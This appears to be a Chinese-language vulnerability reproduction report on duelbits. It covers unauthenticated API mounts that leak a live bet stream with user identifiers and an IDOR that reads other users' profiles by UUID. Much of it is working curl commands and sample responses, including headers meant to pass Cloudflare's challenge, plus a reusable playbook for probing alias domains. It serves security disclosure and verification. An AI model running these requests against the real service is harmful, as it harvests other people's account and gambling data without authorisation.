# duelbits /ws 零凭据读取面：全站实时注单流 + 他人用户档案（三个等价 mount）

## 0. 面清单与三个 mount（同一后端）

| 端点 | 效果 |
|---|---|
| `GET /user/bets/live` | 全站实时注单流，含 bet/win 金额 + 内嵌 user 对象 |
| `GET /user/{uuid}/profile` | 按任意 UUID 读他人档案（wagered / totalBets / averageBet / favoriteGames） |
| `GET /leaderboard` | 零凭据可取 userId 列表（UUID 来源） |
| `GET /games/duel` | 74 条 games + 11 条 history（可作逐字节同后端判据） |
| `GET /config/levels` | 等级配置（可作逐字节同后端判据） |

挂载形态（三条均指向同一后端同一路由表）：

- **A**：`https://ws.duelbits.com/<path>`
- **B**：`https://duelbits.com/ws/<path>`
- **C**：`https://duelbits.io/ws/<path>` ← 第二品牌生产域（**独立采集点**）

判定同后端的硬证据：

| 请求 | 结果 |
|---|---|
| `GET duelbits.com/ws/config/levels` 与 `GET duelbits.io/ws/config/levels` | 均 `200 | 16464`，sha `12bd55f226daa1b0` **逐字节相同** |
| `GET ws.duelbits.com/games/duel` 与 `GET duelbits.io/ws/games/duel` | 均 `200 | 55043`，sha `87470b3e73476c68` **逐字节相同** |
| `GET duelbits.io/ws/zz-nonexist-9182` | `404 | 44` `{"statusCode":404,"code":"general.NotFound"}`（NestJS catch-all 固定指纹） |

## 1. 前置（缺一不可）

- 零凭据：不带 `Authorization`、不带 `Cookie`、无 token、无账号。
- `curl -sk --noproxy '*' --path-as-is` 直连。走平台 mitm 代理会改写/剥离请求头，产生假阴性或假阳性。
- 必须带桌面 UA + `sec-ch-ua` 客户端提示头，否则先吃 Cloudflare Managed Challenge（403 + 约 5639B `Just a moment...` 挑战页）。
- **duelbits.io 特殊约束**：必须经 Cloudflare **正常 DNS 解析**访问；直连 CloudFront 边缘（`--resolve duelbits.io:443:<edge_ip>`）时 `/` 与 `/ws/config/levels` 均返回 `403|919 Request blocked`，属伪影，**不要用 --resolve 打边缘**。
- 建议串行 ≥2s，只读，不做批量。

```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
CH='sec-ch-ua: "Chromium";v="130", "Google Chrome";v="130", "Not?A_Brand";v="99"'
P=(--noproxy '*' --path-as-is -sk -m 25 -A "$UA" -H "$CH" \
   -H 'sec-ch-ua-mobile: ?0' -H 'sec-ch-ua-platform: "Windows"' \
   -H 'Accept-Language: en-US,en;q=0.9' -H 'Origin: https://<brand-host>' \
   -H 'Accept: application/json, text/plain, */*')
```

## 2. 基线三态校准（必做，否则 200/404 无法判读）

```bash
# 阳性基线：证明出口/请求头组合能拿到后端 JSON，而不是 CF 挑战页
curl "${P[@]}" -w '%{http_code}|%{size_download}|%{content_type}\n' -o /dev/null \
  'https://<mount>/config/levels'
#   期望 200 | 16464 | application/json

# 阴性基线：未注册路径的固定指纹，用于区分「路由不存在」与「路由存在但鉴权」
curl "${P[@]}" -w '%{http_code}|%{size_download}\n' \
  'https://<mount>/zz-nonexist-9182'
#   期望 404 | 44 | {"statusCode":404,"code":"general.NotFound"}
#   再打 /zz-nonexist-9182/qq-nonexist-7731（同深度随机对照）应为同 sha，
#   以排除通配 :id 路由污染
```

## 3. 主判据：`GET /user/bets/live`

```bash
curl "${P[@]}" -D res/bets_live.hdr -o res/bets_live.body \
  -w '%{http_code}|%{size_download}|%{content_type}\n' \
  'https://<mount>/user/bets/live'
#   命中：200 | 23k~26k | application/json; charset=utf-8（随实时滚动变化）
```

响应结构（顶层四键）：

```json
{"all":[{"id":"41d57657-...","timestamp":1794562121405.3342,
         "game":"evolution:DuelbitsBlackjack4","title":"Duelbits Blackjack 4",
         "bet":2100,"win":7200,
         "user":{"id":"eb0d10af-73bf-5c94-b55d-354ae760362e",
                 "displayName":"...","registered":1613605342655,
                 "authRole":0,"level":8,"verified":true,"progress":0.9885704},
         "large":false,"lucky":false,"originalAmount":null,"label":null,"icon":null}],
 "large":[...],"lucky":[...],"wins":[...]}
```

- 条数：`all=11 / large=11 / lucky=11 / wins=31`（合计 64）
- 每条键：`id, timestamp, game, title, bet, win, user, large, lucky, originalAmount, label, icon`
- `all` 内 distinct `user.id` = 6（零凭据下即拿到 6 个真实账号）
- `authRole` 分布 `{0:10, 15:1}` ⇒ 匿名曝露了 1 个 authRole=15 的运营角色账号
- `user.id` 混用 UUID 与 SteamID64 两种命名空间，可直接喂给 `/user/{id}/profile`

判据：多 mount **结构键与条数完全一致**，仅因实时滚动导致 sha/字节数微差 ⇒ 同一后端同一路由，多个入口都漏挂鉴权。

## 4. 第二面：`GET /user/{uuid}/profile`（IDOR）

```bash
# ① 取 UUID：/leaderboard 或 /user/bets/live 的 all[].user.id
curl "${P[@]}" 'https://<mount>/leaderboard'

# ② 换 UUID 读他档
curl "${P[@]}" -w '%{http_code}|%{size_download}\n' \
  'https://<mount>/user/<uuid>/profile'
#   命中：200 | ~482B JSON（wagered/totalBets/averageBet/favoriteGames/注册时间/level/verified）
#   换不同 UUID 返回不同用户 ⇒ 无归属校验
```

## 5. 第三入口：第二品牌域 `duelbits.io` 的独立复核

### 5.1 为什么它值得单列
- 它此前只作为前端 `APIConfig-*.js` 里的「厂商别名」出现（`duelbits.io / duelbits.net / duelbits.bet` 各自独立 profile，oAuth 均指同一上游），**从未有人对其 `/ws` 发过请求**。
- 公开首页 `200 | 75594` 与 canary 站 `index.html` 长度一致、`difflib similarity=0.978`（差异仅为 Vite 文件名 hash）⇒ 同一份源码的两次构建，**正在运营的第二品牌生产入口**，不是遗留域。
- `openssl s_client -servername canary.duelbits.com -connect <edge>:443` → `subject=CN=duelbits.io, SAN=DNS:duelbits.io, DNS:*.duelbits.io`。

### 5.2 请求与回显

```bash
curl -sk --noproxy '*' -H 'Origin: https://duelbits.io' \
     -H 'Accept: application/json, text/plain, */*' \
     -o io_bets_live.json -w '%{http_code}|%{size_download}|%{content_type}\n' \
     "https://duelbits.io/ws/user/bets/live"
#   → 200 | 23951 | application/json; charset=utf-8
#     顶层 {all:11, large:11, lucky:11, wins:31}，all 内 2 个不同 user.id（匿名请求者拿到他人注单）
#     每条含 user.id / displayName / registered / authRole / level / verified / progress 与 bet/win

curl -sk --noproxy '*' "https://duelbits.io/ws/leaderboard"  # → 200 | 69751
curl -sk --noproxy '*' "https://duelbits.io/ws/games/duel"   # → 200 | 55043 sha=87470b3e73476c68
```

### 5.3 阴性对照（排除「该域全站无条件放行」）

```bash
curl -sk --noproxy '*' "https://duelbits.io/ws/user/kyc"        # → 403 | 45 {"statusCode":403,"code":"general.Forbidden"} sha=5ad97fefa4668805
curl -sk --noproxy '*' "https://duelbits.io/ws/user/fetch-data" # → 403 | 45 同 sha
```

⇒ 同域、同批请求头下 403 与 200 并存，差异来自端点而非 WAF / 头 / 地域。

## 6. 阴性对照（决定结论成立与否，不能省）

同主机、同批请求头、同会话，无凭据：

| 端点 | 期望 |
|---|---|
| `GET /betradar/tickets` | 403 / 45B / `{"statusCode":403,"code":"general.Forbidden"}` |
| `GET /betradar/freebets` | 403 / 45B |
| `GET /rewards` | 403 / 45B（两 mount 逐字节同 sha） |
| `GET /user/kyc`、`GET /user/fetch-data` | 403 / 45B（duelbits.io 实测） |
| `GET /zz-nonexist-9182[...]` | 404 / 44B general.NotFound |

`/betradar/tickets` 与 `/user/bets/live` 同批头同会话下 403 vs 200 ⇒ 差异来自端点本身，而非 UA/头/地域/全站放行。

## 7. 影响边界（不夸大）

- 已实证：匿名 1 个 GET 即得全站实时注单流 64 条 + 6 个真实账号的 `{UUID/SteamID64, displayName, 毫秒注册时间, authRole, level, verified, progress}` + 每笔 `bet`/`win` 金额与币种汇率；`/games/duel`（74 条 + 11 条历史）与 `/leaderboard`（数百账号量级）同样零凭据。
- 字段白名单扫描（整份 JSON 小写全文计数全为 0）：`email / wallet / balance / address / kyc / phone / token / secret / password / withdraw / deposit` ⇒ **无 PII、无资金账户字段**。
- 未取得：邮箱、余额、钱包地址、KYC、订单（这些仍在 403 之后，已用 403 对照实测）。
- 定性 **medium**：不构成账号接管或资金操作；它是「他人博彩流水的第 N 条 REST 信道」+ 账号属性枚举面。
- **第三入口的增量**：第二品牌域同样零凭据，可作为**独立采集点**与**跨域 CORS / 风控绕过面**；不重复计入更高危。

## 8. 证伪条件（复核时先想这几条）

1. 若同一请求改发 `/user/bets/my` → 403 而 `/user/bets/live` → 200，说明这是「公开频道 vs 私有频道」的产品设计而非漏挂鉴权；但响应内嵌 `registered`/`authRole`/`verified`/`progress` 四个字段已超出公开 UI 所需，最坏情况降级为「公开功能附加超量账号属性」，仍应为 medium 或 low。
2. 若响应中的 user 对象集合恒等于 1（只回本方数据）则属正常；实测 `all` 内就 ≥2 个不同 `user.id` 且本会话无任何账号 ⇒ 非本方数据。
3. 若 user.id 被证明是伪造/脱敏值，则影响应下调；实测为真实 UUID 与 SteamID64 混用，与 `/user/{id}/profile` 的命名空间一致。
4. **第三入口专项**：若 `duelbits.io/ws/*` 的响应体与 `ws.duelbits.com` 的差异不能只用「实时滚动数据」解释（结构键不同、user 对象字段集不同），则不是同一后端。实测 `games/duel` 与 `config/levels` 逐字节同 sha、`bets/live` 结构键完全一致。
5. 若 `duelbits.io/ws/user/kyc` 也 200，则该域是全站无鉴权而非端点漏挂 ⇒ 实测 403|45。

## 9. 常见失败原因

| 现象 | 原因 |
|---|---|
| 403 + 约 5639B `Just a moment...` | 缺桌面 UA / sec-ch-ua，吃了 Cloudflare Managed Challenge |
| 403 + 45B `general.Forbidden` | 打到了受保护端点（如 /betradar/*、/rewards、/user/kyc），换 /user/bets/live |
| **403 + 919B `Request blocked`** | **直连了 CloudFront 边缘**（用了 `--resolve`），改走 Cloudflare 正常 DNS 解析 |
| 404 SPA 兜底页 | 打到了前端域，没走 `/ws` 前缀或 ws 子域 |
| 404 + 44B `general.NotFound` | 路径拼错，或走了错误的 mount |
| curl 000 / 空响应 | 走了平台 mitm 代理，未加 `--noproxy '*'` |
| UUID 格式错 | 需 36 位 UUID；用户 id 混有 SteamID64 数字形态，取 leaderboard 的 UUID 更稳 |

## 10. 复用价值（同类目标的通用打法）

「一个后端被多个品牌域 / 多个路径前缀复用」的场景：

1. **品牌域枚举就是鉴权覆盖面的重复采样点**。从前端 `APIConfig*.js` / 构建产物里提取全部别名域，逐个打同一路由；同一后端若在某品牌域漏挂鉴权，就等于多了一个独立采集入口。
2. 用**静态配置端点**（`/config/levels`）和**确定性内容端点**（`/games/duel`）做逐字节 sha 比对来判定「同后端」，不要靠肉眼比结构。
3. 阴性对照必须落在**同域同批头**上（本例 /ws/user/kyc 403 vs /ws/user/bets/live 200），否则无法排除 WAF/头/地域解释。
4. 遇到 `403|919 Request blocked` 先怀疑是直连了 CDN 边缘层（两级架构），改走前置 CF 正常解析再判。